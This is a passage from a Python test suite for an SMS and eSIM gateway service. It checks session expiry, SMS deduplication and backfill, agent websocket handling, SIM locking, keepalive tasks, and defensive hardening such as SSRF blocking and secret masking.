            assert c1.post("/api/v1/auth/login", json={"password": ADMIN_PW}).status_code == 200
            assert c2.post("/api/v1/auth/login", json={"password": ADMIN_PW}).status_code == 200
            # a later login used to DELETE the earlier session (expires_at < now*1000)
            assert c1.post("/api/v1/auth/login", json={"password": ADMIN_PW}).status_code == 200
            assert c1.get("/api/v1/status").status_code == 200
            assert c2.get("/api/v1/status").status_code == 200
            rows = app.state.db.query("SELECT created_at, expires_at FROM sessions")
            assert len(rows) == 3
            now = int(time.time())
            for row in rows:
                assert abs(row["created_at"] - now) < 120, row
                assert row["expires_at"] > now + 60, row  # seconds, not milliseconds

    def test_expire_sessions_keeps_live_rows(self, client):
        db = client.app.state.db
        now = int(time.time())
        db.execute(
            "INSERT INTO sessions(token_hash, username, created_at, expires_at) VALUES (?,?,?,?)",
            ("expired-hash", "admin", now - 100, now - 10),
        )
        before = db.scalar("SELECT COUNT(*) FROM sessions")
        assert before >= 1
        assert db.expire_sessions() == 1
        assert db.scalar("SELECT COUNT(*) FROM sessions") == before - 1

    def test_expired_session_rejected_and_revoked(self, client):
        from app.auth import hash_token

        db = client.app.state.db
        now = int(time.time())
        db.execute(
            "INSERT INTO sessions(token_hash, username, created_at, expires_at) VALUES (?,?,?,?)",
            (hash_token("old-token"), "admin", now - 1000, now - 5),
        )
        from app.auth import sign_cookie

        cookie = sign_cookie(client.app.state.settings.session_secret, "old-token")
        client.cookies.set("asgw_session", cookie)
        assert client.get("/api/v1/status").status_code == 401
        assert db.scalar("SELECT COUNT(*) FROM sessions WHERE token_hash=?", (hash_token("old-token"),)) == 0


class TestSmsDedupe:
    """P1: dedupe dropped real messages / merged unrelated ones."""

    @staticmethod
    def _live(client):
        from app.live import LiveService

        return LiveService(client.app.state.db, client.app.state.hub, client.app.state.notifier)

    def test_outgoing_is_never_content_deduped(self, client):
        live = self._live(client)
        now = int(time.time() * 1000)
        base = {"direction": "out", "slot_index": 0, "address": "+1555000", "body": "keepalive", "ts": now}
        assert live.insert_sms(dict(base)) is not None
        assert live.insert_sms({**base, "ts": now + 1000}) is not None
        assert live.insert_sms({**base, "ts": now + 2000}) is not None
        assert client.app.state.db.scalar("SELECT COUNT(*) FROM sms_messages") == 3

    def test_incoming_with_system_id_is_not_merged_by_body(self, client):
        live = self._live(client)
        now = int(time.time() * 1000)
        a = {"direction": "in", "slot_index": 0, "address": "+1555", "body": "验证码 123456", "ts": now,
             "system_sms_id": 1}
        b = {**a, "system_sms_id": 2, "ts": now + 5000}
        assert live.insert_sms(dict(a)) is not None
        assert live.insert_sms(b) is not None, "two distinct SMS with identical text must both be stored"
        # the same system id twice IS a duplicate
        assert live.insert_sms({**b, "ts": now + 6000}) is None

    def test_same_system_id_after_factory_reset_different_address(self, client):
        live = self._live(client)
        now = int(time.time() * 1000)
        first = {"direction": "in", "slot_index": 0, "address": "+111", "body": "hi", "ts": now, "system_sms_id": 1}
        # after a factory reset SMS ids restart, but a *different* sender is a real message
        second = {**first, "address": "+222", "ts": now + 1000}
        assert live.insert_sms(dict(first)) is not None
        assert live.insert_sms(second) is not None
        assert client.app.state.db.scalar("SELECT COUNT(*) FROM sms_messages") == 2

    def test_repeated_broadcast_same_system_id_deduped(self, auth, agent):
        agent.send_sms_received(system_sms_id=900, body="same broadcast")
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        agent.send_sms_received(system_sms_id=900, body="same broadcast")
        time.sleep(0.25)
        assert auth.get("/api/v1/sms").json()["total"] == 1

    def test_content_fallback_only_without_system_id(self, client):
        live = self._live(client)
        now = int(time.time() * 1000)
        rec = {"direction": "in", "slot_index": 0, "address": "+100", "body": "same", "ts": now}
        assert live.insert_sms(dict(rec)) is not None
        assert live.insert_sms({**rec, "ts": now + 1000}) is None  # fingerprint window dedupes
        assert live.insert_sms({**rec, "body": "different"}) is not None

    def test_outbound_api_and_keepalive_merged_on_backfill(self, auth, agent):
        # 1. API send records outbound with system_sms_id=NULL
        res = auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+15550001111", "body": "api out"})
        assert res.status_code == 200
        api_row = res.json()["message"]
        assert api_row["system_sms_id"] is None and api_row["source"] == "api"

        # 2. Keepalive records outbound with system_sms_id=NULL
        ka_row = auth.app.state.live.record_outgoing(
            slot_index=1, address="+85290001234", body="ka out", sub_id=5, source="keepalive"
        )
        assert ka_row["system_sms_id"] is None and ka_row["source"] == "keepalive"

        # 3. Backfill returns the same two sent messages from Android with real system_sms_ids
        agent.sms_history = [
            {"system_sms_id": 201, "direction": "out", "slot_index": 0, "sub_id": 2,
             "address": "+15550001111", "body": "api out", "ts": api_row["ts"] + 1500},
            {"system_sms_id": 202, "direction": "out", "slot_index": 1, "sub_id": 5,
             "address": "+85290001234", "body": "ka out", "ts": ka_row["ts"] + 2500},
        ]
        sync_res = auth.post("/api/v1/sms/sync", json={"limit": 50, "full": True}).json()
        assert sync_res["inserted"] == 0
        assert sync_res["merged"] == 2
        assert auth.get("/api/v1/sms").json()["total"] == 2

        rows = {r["body"]: r for r in auth.get("/api/v1/sms").json()["messages"]}
        assert rows["api out"]["id"] == api_row["id"] and rows["api out"]["system_sms_id"] == 201
        assert rows["ka out"]["id"] == ka_row["id"] and rows["ka out"]["system_sms_id"] == 202

        # Re-syncing is a pure no-op
        again = auth.post("/api/v1/sms/sync", json={"limit": 50, "full": True}).json()
        assert again["inserted"] == 0 and again["merged"] == 0

    def test_inbound_sid_none_merged_with_backfill_sid(self, auth, agent):
        ts = int(time.time() * 1000)
        # Real-time sms_received arrives without system_sms_id
        agent.send("sms_received", {
            "slot_index": 0, "sub_id": 2, "address": "+1555999",
            "body": "login code 654321", "received_at": ts, "system_sms_id": None,
        })
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        stored = auth.get("/api/v1/sms").json()["messages"][0]
        assert stored["system_sms_id"] is None

        # Backfill carries the real system_sms_id within the 30-min window → merged, not duplicated
        agent.sms_history = [
            {"system_sms_id": 301, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+1555999", "body": "login code 654321", "ts": ts + 2000},
        ]
        res = auth.post("/api/v1/sms/sync", json={"limit": 50, "full": True}).json()
        assert res["inserted"] == 0 and res["merged"] == 1
        msgs = auth.get("/api/v1/sms").json()
        assert msgs["total"] == 1
        assert msgs["messages"][0]["id"] == stored["id"]
        assert msgs["messages"][0]["system_sms_id"] == 301

    def test_factory_reset_reuses_sid_and_address_not_dropped(self, auth, agent):
        now = int(time.time() * 1000)
        old_ts = now - 3 * 86_400_000
        live = auth.app.state.live
        first = live.insert_sms({
            "direction": "in", "slot_index": 0, "sub_id": 2, "address": "+15550001",
            "body": "before factory reset", "ts": old_ts, "system_sms_id": 1,
        })
        assert first is not None

        # After factory reset, Android reuses _id=1 from the same address days later
        agent.sms_history = [
            {"system_sms_id": 1, "direction": "in", "slot_index": 0, "sub_id": 2,
             "address": "+15550001", "body": "after factory reset", "ts": now},
        ]
        res = auth.post("/api/v1/sms/sync", json={"limit": 50, "since_ts": 0}).json()
        assert res["inserted"] == 1
        assert auth.get("/api/v1/sms").json()["total"] == 2

    def test_sim_switch_mid_backfill_dedupe_and_unknown_slot(self, auth, agent):
        now = int(time.time() * 1000)
        # Before SIM switch: sms_received on slot 0 without sid, plus another with sid=88
        agent.send("sms_received", {
            "slot_index": 0, "sub_id": 2, "address": "+1555777",
            "body": "pre-switch no sid", "received_at": now - 5000, "system_sms_id": None,
        })
        agent.send_sms_received(address="+1555888", body="pre-switch with sid", system_sms_id=88, slot_index=0, sub_id=2)
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 2)

        # After eSIM switch, old sub_id is deactivated so agent reports slot_index=None during backfill
        agent.sms_history = [
            {"system_sms_id": 76, "direction": "in", "slot_index": None, "sub_id": 99,
             "address": "+1555666", "body": "historical unknown slot", "ts": now - 10_000},
            {"system_sms_id": 77, "direction": "in", "slot_index": None, "sub_id": 99,
             "address": "+1555777", "body": "pre-switch no sid", "ts": now - 4000},
            {"system_sms_id": 88, "direction": "in", "slot_index": None, "sub_id": 99,
             "address": "+1555888", "body": "pre-switch with sid", "ts": now},
        ]
        res = auth.post("/api/v1/sms/sync", json={"limit": 2, "full": True}).json()
        assert res["inserted"] == 1 and res["merged"] == 1
        all_msgs = auth.get("/api/v1/sms").json()["messages"]
        assert len(all_msgs) == 3
        by_body = {m["body"]: m for m in all_msgs}
        # Merged row preserves known slot_index=0 and acquires sid=77
        assert by_body["pre-switch no sid"]["slot_index"] == 0
        assert by_body["pre-switch no sid"]["system_sms_id"] == 77
        # Truly unknown historical slot remains None (never fabricated as SIM1)
        assert by_body["historical unknown slot"]["slot_index"] is None


class TestSmsSlotResolution:
    """P1: a missing slot_index must never be presented as SIM1."""

    def test_sms_sub_id_resolves_to_slot_index(self, auth, agent):
        agent.send("sms_received", {"sub_id": 5, "address": "+85290000000", "body": "hello",
                                    "received_at": int(time.time() * 1000), "system_sms_id": 4242})
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        msg = auth.get("/api/v1/sms").json()["messages"][0]
        assert msg["slot_index"] == 1 and msg["sub_id"] == 5

    def test_unknown_sub_id_keeps_slot_none(self, auth, agent):
        agent.send("sms_received", {"sub_id": 999, "address": "+1", "body": "who?",
                                    "received_at": int(time.time() * 1000), "system_sms_id": 4243})
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 1)
        msg = auth.get("/api/v1/sms").json()["messages"][0]
        assert msg["slot_index"] is None

    def test_notification_text_says_unknown_slot(self, auth, agent, mock_http):
        auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/x"},
        })
        agent.send("sms_received", {"sub_id": 777, "address": "+1", "body": "hi",
                                    "received_at": int(time.time() * 1000), "system_sms_id": 4244})
        assert _wait(lambda: len(mock_http) == 1), mock_http
        body = mock_http[0]["json"]["body"]
        assert body.startswith("未知卡槽")
        assert "SIM1" not in body and "卡槽1" not in body

    def test_slot_label_helper(self):
        from app.live import slot_label

        assert slot_label(None) == "未知卡槽"
        assert slot_label(0) == "卡槽1"
        assert slot_label(1) == "卡槽2"


class TestAgentReplaceAndStale:
    """P1: replacement ordering, heartbeat/stale detection, watchdog."""

    def test_agent_replacement_never_flashes_offline(self, auth):
        import contextlib

        hub = auth.app.state.hub
        events: list[str] = []
        original = hub._on_agent_change

        async def spy(payload):
            events.append(payload["event"])
            if original is not None:
                await original(payload)

        hub.set_callbacks(on_agent_change=spy)
        old_ws = auth.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}")
        old_mock = MockAgent(old_ws.__enter__()).start()
        try:
            assert _wait(lambda: hub.connected)
            time.sleep(0.05)
            old_conn = hub.state.connection_id

            new_ws = auth.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}")
            new_mock = MockAgent(new_ws.__enter__()).start()
            try:
                assert _wait(lambda: hub.state.connection_id not in (None, old_conn))
                assert hub.connected is True
                time.sleep(0.25)
                # the new socket took over atomically: no offline flash at all
                assert "disconnected" not in events, events
                assert events.count("connected") >= 2, events
            finally:
                new_mock.stop()
                with contextlib.suppress(Exception):
                    new_ws.__exit__(None, None, None)
        finally:
            old_mock.stop()
            with contextlib.suppress(Exception):
                old_ws.__exit__(None, None, None)
            hub.set_callbacks(on_agent_change=original)

    def test_replaced_socket_pending_rpc_fails_fast(self, auth):
        import contextlib

        from app.ws_hub import AgentDisconnected

        hub = auth.app.state.hub
        old_ws = auth.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}")
        MockAgent(old_ws.__enter__())  # silent: keeps the RPC pending
        assert _wait(lambda: hub.connected)

        async def scenario():
            task = asyncio.ensure_future(hub.send_command("get_status", {}, timeout=10))
            await asyncio.sleep(0.05)
            assert hub.status_snapshot()["pending_commands"] == 1
            return task

        task = auth.portal.call(scenario)

        async def wait_failure():
            try:
                await asyncio.wait_for(task, timeout=5)
            except AgentDisconnected as exc:
                return str(exc)
            return None

        new_ws = auth.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}")
        new_mock = MockAgent(new_ws.__enter__()).start()
        try:
            reason = auth.portal.call(wait_failure)
            assert reason == "代理连接已重建", reason
            assert hub.connected is True
        finally:
            new_mock.stop()
            with contextlib.suppress(Exception):
                new_ws.__exit__(None, None, None)
            with contextlib.suppress(Exception):
                old_ws.__exit__(None, None, None)

    def test_stale_agent_blocks_commands_fast(self, auth, agent):
        from app.ws_hub import STALE_AGENT_MESSAGE, AgentOffline

        hub = auth.app.state.hub
        snap = hub.status_snapshot()
        assert snap["agent_stale"] is False and snap["agent_online"] is True
        # 46 s of silence
        hub.state.last_seen = hub.clock() - 46_000
        assert hub.status_snapshot()["agent_stale"] is True

        async def call():
            try:
                await hub.send_command("get_status", {})
            except AgentOffline as exc:
                return exc
            return None

        started = time.time()
        exc = auth.portal.call(call)
        assert isinstance(exc, AgentOffline)
        assert str(exc) == STALE_AGENT_MESSAGE and "心跳超时" in str(exc)
        assert time.time() - started < 2  # fail fast, not a 45 s RPC timeout
        res = auth.post("/api/v1/status/refresh")
        assert res.status_code == 503 and res.json()["code"] == "AGENT_STALE"
        assert "心跳超时" in res.json()["error"]

    def test_watchdog_closes_silent_agent(self, auth, agent):
        from app.ws_hub import CLOSE_HEARTBEAT_TIMEOUT, ConnectionHub

        hub = auth.app.state.hub
        assert isinstance(hub, ConnectionHub)
        hub.heartbeat_timeout_ms = 1  # pretend 60 s elapsed
        hub.stale_after_ms = 0
        hub.state.last_seen = hub.clock() - 61_000
        assert auth.portal.call(hub.check_heartbeat) is True
        assert _wait(lambda: hub.connected is False)
        snap = hub.status_snapshot()
        assert snap["agent_online"] is False and snap["agent_stale"] is False
        assert CLOSE_HEARTBEAT_TIMEOUT == 4002

    def test_watchdog_task_started_and_stopped(self, app_factory):
        app = app_factory()
        with TestClient(app):
            assert app.state.watchdog_task is not None
            assert not app.state.watchdog_task.done()
        assert app.state.watchdog_task is None or app.state.watchdog_task.done()


class TestUiBroadcastStall:
    """P1: a sleeping browser tab must never stall the agent receive loop."""

    def test_slow_ui_send_does_not_block_sms_ingest(self, auth, agent):
        import asyncio as aio

        from app.ws_hub import UI_STALL_LIMIT

        hub = auth.app.state.hub

        class BlockingUi:
            """A suspended tab: its send never completes until we release it."""

            def __init__(self):
                self.release = None
                self.started = False

            async def send_text(self, text):
                self.started = True
                if self.release is None:
                    self.release = aio.Event()
                await self.release.wait()

        class HealthyUi:
            def __init__(self):
                self.frames = []

            async def send_text(self, text):
                self.frames.append(text)

        stuck, healthy = BlockingUi(), HealthyUi()
        hub._ui_clients.add(stuck)
        hub._ui_clients.add(healthy)
        try:
            started = time.time()
            # the wedged tab holds its send for ~1.5 s; broadcast must return
            # anyway (bounded by UI_SEND_TIMEOUT) and must still reach the good tab
            sent = auth.portal.call(lambda: hub.broadcast("status", {"probe": 1}))
            elapsed = time.time() - started
            assert elapsed < 3.0, elapsed
            assert stuck.started is True
            assert healthy.frames, "healthy client must still receive the event"
            assert sent == 1, "only the healthy client counts as reached"
            # one slow broadcast is tolerated; UI_STALL_LIMIT consecutive
            # timeouts evict the client so it can never leak forever
            assert hub._ui_misses.get(stuck, 0) == 1
            for _ in range(UI_STALL_LIMIT - 1):
                if stuck not in hub._ui_clients:
                    break
                auth.portal.call(lambda: hub.broadcast("status", {"probe": 2}))
            assert stuck not in hub._ui_clients, "stalled client must be evicted"
            assert healthy in hub._ui_clients
        finally:
            hub._ui_clients.discard(stuck)
            hub._ui_clients.discard(healthy)
            hub._ui_misses.pop(stuck, None)
            if stuck.release is not None:
                stuck.release.set()

    def test_status_callback_is_not_blocking(self, auth, agent):
        hub = auth.app.state.hub
        started = time.time()

        class SlowUi:
            async def send_text(self, text):
                await asyncio.sleep(1.0)

        slow = SlowUi()
        hub._ui_clients.add(slow)
        try:
            agent.send_status(battery_pct=55)  # ingest must return immediately
            assert _wait(lambda: auth.get("/api/v1/status").json()["battery_pct"] == 55, timeout=2)
            assert time.time() - started < 0.9
        finally:
            hub._ui_clients.discard(slow)


class TestSimLock:
    """P1: SIM-mutating operations are serialized (409 while busy)."""

    def test_enable_rejected_while_switch_in_flight(self, auth, agent):
        hub = auth.app.state.hub
        acquired, release = threading.Event(), threading.Event()

        async def hold():
            async with hub.sim_lock:
                acquired.set()
                while not release.is_set():
                    await asyncio.sleep(0.02)

        auth.portal.start_task_soon(hold)
        assert acquired.wait(3)
        try:
            for path, payload in (
                ("/api/v1/esim/enable", {"slot_index": 0, "se_index": 0, "iccid": "8901260000000000002"}),
                ("/api/v1/esim/download", {"slot_index": 0, "se_index": 0, "activation_code": "LPA:1$x$y"}),
                ("/api/v1/sms/send", {"slot_index": 0, "to": "+1", "body": "x"}),
            ):
                res = auth.post(path, json=payload)
                assert res.status_code == 409, (path, res.text)
                body = res.json()
                assert body["code"] == "SIM_BUSY" and body["ok"] is False
                assert "另一个切卡" in body["error"]
            assert hub.status_snapshot()["sim_busy"] is True
        finally:
            release.set()
            assert _wait(lambda: not hub.sim_lock.locked(), timeout=3)
        assert hub.status_snapshot()["sim_busy"] is False
        # once released, the same call goes through
        assert auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+1", "body": "x"}).status_code == 200

    def test_keepalive_run_rejected_while_busy(self, auth, agent):
        task = auth.post("/api/v1/keepalive", json={
            "name": "ka", "interval_hours": 1, "slot_index": 0, "keep_iccid": "8901260000000000002",
            "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        hub = auth.app.state.hub
        release = threading.Event()
        acquired = threading.Event()

        async def hold():
            async with hub.sim_lock:
                acquired.set()
                while not release.is_set():
                    await asyncio.sleep(0.02)

        future = auth.portal.start_task_soon(hold)
        assert acquired.wait(2)
        try:
            res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
            assert res.status_code == 409 and res.json()["code"] == "SIM_BUSY"
        finally:
            release.set()
            assert future is not None

    def test_switch_updates_cache_and_slots(self, auth, agent):
        auth.get("/api/v1/esim/profiles?slot_index=0")
        res = auth.post("/api/v1/esim/enable",
                        json={"slot_index": 0, "se_index": 1, "iccid": "8901400000000000003"})
        assert res.status_code == 200, res.text
        cached = auth.get("/api/v1/esim/profiles?slot_index=0&refresh=false").json()
        enabled = [p["iccid"] for se in cached["ses"] for p in se["profiles"] if p["state"] == "enabled"]
        assert enabled == ["8901400000000000003"]
        status = auth.get("/api/v1/status").json()
        slot0 = [s for s in status["slots"] if s["slot_index"] == 0][0]
        assert slot0["enabled_iccid"] == "8901400000000000003"


class TestKeepaliveReliability:
    def _create(self, auth, **over):
        payload = {
            "name": "ka", "interval_days": 7, "interval_hours": 0, "slot_index": 0,
            "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
            "restore_previous": True,
        }
        payload.update(over)
        return auth.post("/api/v1/keepalive", json=payload)

    def test_interval_change_recomputes_next_run(self, auth):
        task = self._create(auth).json()["task"]
        before = task["next_run_at"]
        upd = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"interval_days": 1}).json()["task"]
        assert upd["enabled"] is True
        assert upd["next_run_at"] < before
        assert abs(upd["next_run_at"] - (int(time.time() * 1000) + 86_400_000)) < 60_000

    def test_single_list_profiles_per_run(self, auth, agent):
        task = self._create(auth).json()["task"]
        agent.clear_commands()
        assert auth.post(f"/api/v1/keepalive/{task['id']}/run").status_code == 200
        assert len(agent.commands_of("list_profiles")) == 1
        assert len(agent.commands_of("send_sms")) == 1

    def test_active_runs_is_per_instance(self, app_factory):
        app1, app2 = app_factory(), app_factory()
        with TestClient(app1), TestClient(app2):
            assert app1.state.keepalive.active_runs is not app2.state.keepalive.active_runs
            app1.state.keepalive.active_runs.add(1)
            assert app2.state.keepalive.active_runs == set()

    def test_timeout_restores_previous_profile(self, auth, agent):
        task = self._create(auth).json()["task"]
        ka = auth.app.state.keepalive
        before = time.time()
        ka.switch_settle_secs = 5.0
        ka.run_timeout_secs = 1.0
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502, res.text
        body = res.json()
        assert "超时" in body["error"]
        # switched to keep card, then best-effort restored the previous one
        enables = [c["payload"]["iccid"] for c in agent.commands_of("enable_profile")]
        assert enables == ["8901260000000000002", "8901260000000000001"], enables
        assert time.time() - before < 8

    def test_failed_restore_notes_card_state(self, auth, agent):
        task = self._create(auth).json()["task"]
        calls = {"n": 0}
        original = agent._cmd_enable_profile

        def flaky(payload):
            calls["n"] += 1
            if calls["n"] >= 2:
                raise AssertionError("modem busy")
            return original(payload)

        agent._cmd_enable_profile = flaky
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 200, res.text
        detail = res.json()["run"]["detail"]
        assert any("恢复原配置失败" in line for line in detail)
        assert any("⚠️ 卡可能停留在保号卡" == line for line in detail)
        assert "停留在保号卡" in res.json()["run"]["error"]


class TestGhostSlots:
    """P1: a cached slot snapshot must not resurrect removed SIMs."""

    def test_slots_known_flag(self, auth, agent):
        hub = auth.app.state.hub
        assert hub.state.slots_known is True
        snap = hub.status_snapshot()
        assert "slots_known" in snap and snap["slots_known"] is True

    def test_live_empty_slots_win_over_cache(self, auth, agent):
        # prime the cache with the two SIMs the agent reported
        status = auth.get("/api/v1/status").json()
        assert len(status["slots"]) == 2
        db = auth.app.state.db
        assert len(db.cached_slots()) == 2
        # the user pulls both SIMs: the agent now reports an empty list
        agent.send("status", {"battery_pct": 50, "charging": False, "slots": []})
        assert _wait(lambda: auth.get("/api/v1/status").json()["slots"] == [])
        # cached rows still exist, but must not be shown as ghost SIM cards
        assert len(db.cached_slots()) == 2
        assert auth.get("/api/v1/status").json()["slots"] == []


class TestHttpHardening:
    def test_ui_ws_unauthorized_gets_4401(self, client):
        from starlette.websockets import WebSocketDisconnect

        with pytest.raises(WebSocketDisconnect) as excinfo:
            with client.websocket_connect("/ws/ui") as ws:
                ws.receive_text()
        assert excinfo.value.code == 4401

    def test_validation_error_is_readable(self, auth):
        res = auth.post("/api/v1/auth/login", json={"password": "x" * 300})
        assert res.status_code == 422
        body = res.json()
        assert body["ok"] is False and body["code"] == "VALIDATION_ERROR"
        assert "密码" in body["error"]
        res = auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "", "body": "x"})
        assert res.status_code == 422 and res.json()["code"] == "VALIDATION_ERROR"

    def test_security_headers(self, client):
        res = client.get("/api/v1/health")
        assert res.headers["x-content-type-options"] == "nosniff"
        assert res.headers["x-frame-options"] == "DENY"
        assert res.headers["referrer-policy"] == "no-referrer"
        assert client.get("/").headers["x-frame-options"] == "DENY"

    def test_sms_search_escapes_like_wildcards(self, auth, agent):
        now = int(time.time() * 1000)
        agent.sms_history = [
            {"system_sms_id": 1, "direction": "in", "slot_index": 0, "address": "+1", "body": "折扣 100%", "ts": now},
            {"system_sms_id": 2, "direction": "in", "slot_index": 0, "address": "+2", "body": "a_b", "ts": now - 1},
            {"system_sms_id": 3, "direction": "in", "slot_index": 0, "address": "+3", "body": "axb", "ts": now - 2},
            {"system_sms_id": 4, "direction": "in", "slot_index": 0, "address": "+4", "body": "abc", "ts": now - 3},
        ]
        auth.post("/api/v1/sms/sync", json={"limit": 50, "since_ts": 0})
        assert auth.get("/api/v1/sms?search=100%").json()["total"] == 1
        assert auth.get("/api/v1/sms?search=a_b").json()["total"] == 1  # not axb
        assert auth.get("/api/v1/sms?search=%").json()["total"] == 1
        assert auth.get("/api/v1/sms?search=_").json()["total"] == 1

    def test_agent_error_codes_are_translated(self, auth, agent):
        cases = {
            "OMAPI_DENIED": ("estkme 授权被拒绝", 502),
            "OMAPI_UNAVAILABLE": ("OMAPI 不可用", 502),
            "NO_SIM": ("未检测到 SIM 卡", 502),
            "PROFILE_NOT_FOUND": ("未找到该 eSIM 配置", 502),
            "ENABLE_FAILED": ("eSIM 切换失败", 502),
            "SIM_BUSY": ("正忙", 409),
        }
        for code, (needle, status) in cases.items():
            agent.fail_next["enable_profile"] = (f"raw {code} message", code)
            res = auth.post("/api/v1/esim/enable",
                            json={"slot_index": 0, "se_index": 0, "iccid": "8901260000000000002"})
            assert res.status_code == status, (code, res.text)
            body = res.json()
            assert body["code"] == code
            assert needle in body["error"], (code, body["error"])

    def test_sms_denied_translated(self, auth, agent):
        agent.fail_next["send_sms"] = ("SMS_PERMISSION_DENIED", "SMS_DENIED")
        res = auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+1", "body": "x"})
        assert res.status_code == 502
        assert "短信权限被拒绝" in res.json()["error"]

    def test_agent_timeout_message_is_chinese(self, auth, client):
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            MockAgent(ws)  # silent: never answers
            hub = client.app.state.hub
            assert _wait(lambda: hub.connected)

            async def call():
                try:
                    await hub.send_command("get_status", {}, timeout=0.2)
                except Exception as exc:  # noqa: BLE001
                    return exc
                return None

            exc = client.portal.call(call)
            from app.main import _agent_error_to_http

            http = _agent_error_to_http(exc, "get_status")
            assert http.status_code == 504
            assert http.detail["code"] == "AGENT_TIMEOUT"
            assert "手机响应超时" in http.detail["error"]

    def test_bark_and_talk_secrets_masked(self, auth):
        bark = auth.post("/api/v1/notifications", json={
            "name": "b", "kind": "bark", "config": {"device_key": "barkkey123456"},
        }).json()["channel"]
        assert bark["config"]["device_key"] != "barkkey123456"
        assert "barkkey123456" not in json.dumps(bark)
        talk = auth.post("/api/v1/notifications", json={
            "name": "t", "kind": "nextcloud_talk",
            "config": {"server_url": "https://nc.example.com", "username": "u", "password": "pw",
                       "room_token": "roomtok1234"},
        }).json()["channel"]
        assert talk["config"]["room_token"] != "roomtok1234"
        # echoing the mask back keeps the stored secret
        auth.patch(f"/api/v1/notifications/{bark['id']}", json={"config": {"device_key": bark["config"]["device_key"]}})
        stored = json.loads(auth.app.state.notifier.get_row(bark["id"])["config"])
        assert stored["device_key"] == "barkkey123456"
        auth.patch(f"/api/v1/notifications/{talk['id']}", json={"config": {"room_token": talk["config"]["room_token"]}})
        stored = json.loads(auth.app.state.notifier.get_row(talk["id"])["config"])
        assert stored["room_token"] == "roomtok1234"


class TestSsrfNonBlocking:
    def test_dispatch_path_is_fully_async(self, auth, monkeypatch):
        """The notifier must await the async guard (a sync call would stall the loop)."""
        import inspect

        import app.notifications as nmod

        row = {"id": 1, "kind": "webhook", "name": "h", "config": json.dumps({"url": "https://example.com/x"})}
        seen = {}

        async def guard(url, *, allow_private=False):
            seen["url"] = url
            raise nmod.NotificationError("blocked by test guard")

        monkeypatch.setattr(nmod, "ensure_safe_url_async", guard)
        result = asyncio.run(auth.app.state.notifier.dispatch_row(row, "t", "b"))
        assert seen["url"] == "https://example.com/x"
        assert result["ok"] is False and "blocked by test guard" in result["error"]
        assert inspect.iscoroutinefunction(nmod.ensure_safe_url_async)

    def test_loopback_still_blocked_async(self):
        from app.ssrf import UnsafeUrl, ensure_safe_url_async

        with pytest.raises(UnsafeUrl):
            asyncio.run(ensure_safe_url_async("http://127.0.0.1:8787/hook"))
        asyncio.run(ensure_safe_url_async("http://127.0.0.1:8787/hook", allow_private=True))


class TestUvicornHardening:
    def test_token_redaction(self):
        from app.__main__ import _RedactFilter, install_token_redaction

        install_token_redaction()
        import logging as _logging

        record = _logging.LogRecord("uvicorn.access", _logging.INFO, __file__, 1,
                                    'WebSocket /ws/agent?token=super-secret-token&x=1', None, None)
        assert _RedactFilter().filter(record) is True
        assert "super-secret-token" not in record.getMessage()
        assert "token=***" in record.getMessage()

    def test_trusted_proxies_default_and_ping(self, monkeypatch):
        import inspect

        import app.__main__ as main_mod

        src = inspect.getsource(main_mod.main)
        assert 'os.environ.get("GATEWAY_TRUSTED_PROXIES", "127.0.0.1")' in src
        assert "ws_ping_interval=20.0" in src and "ws_ping_timeout=20.0" in src
        assert 'forwarded_allow_ips="*"' not in src

    def test_dead_code_removed(self):
        from app.ws_hub import ConnectionHub

        assert not hasattr(ConnectionHub, "ping_agent")
        hub_src = open("app/ws_hub.py", encoding="utf-8").read()
        assert "_offline_since" not in hub_src
        assert "last_command_at" not in hub_src


class TestAuthThrottleBounds:
    def test_login_attempts_dict_is_capped(self, client):
        from starlette.requests import Request

        authm = client.app.state.auth
        for i in range(authm.MAX_THROTTLE_KEYS * 3):
            req = Request({"type": "http", "client": (f"10.0.{i // 250}.{i % 250}", 1234),
                           "headers": [], "method": "POST", "path": "/"})
            authm.note_failure(req, "admin")
        assert len(authm._login_attempts) <= authm.MAX_THROTTLE_KEYS


class TestSchemaMigration:
    """v1 → v2: rebuild sms_messages without losing a single row."""

    @staticmethod
    def _v1_db(path):
        import sqlite3

        conn = sqlite3.connect(str(path))
        conn.executescript("""
            CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);
            CREATE TABLE sms_messages (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                direction TEXT NOT NULL CHECK (direction IN ('in','out')),
                slot_index INTEGER, sub_id INTEGER, address TEXT NOT NULL, body TEXT NOT NULL,
                ts INTEGER NOT NULL, received_at INTEGER, system_sms_id INTEGER,
                read INTEGER NOT NULL DEFAULT 0, source TEXT NOT NULL DEFAULT 'agent',
                profile_iccid TEXT, fingerprint TEXT, created_at INTEGER NOT NULL,
                UNIQUE (direction, slot_index, system_sms_id),
                UNIQUE (direction, slot_index, address, body, ts)
            );
            CREATE INDEX idx_sms_ts ON sms_messages(ts DESC);
            CREATE INDEX idx_sms_slot ON sms_messages(slot_index, ts DESC);
            CREATE INDEX idx_sms_dir ON sms_messages(direction, ts DESC);
            CREATE INDEX idx_sms_fp ON sms_messages(fingerprint);
            INSERT INTO meta VALUES ('schema_version', '1');
        """)
        for i in range(25):
            conn.execute(
                "INSERT INTO sms_messages(direction, slot_index, address, body, ts, system_sms_id, created_at)"
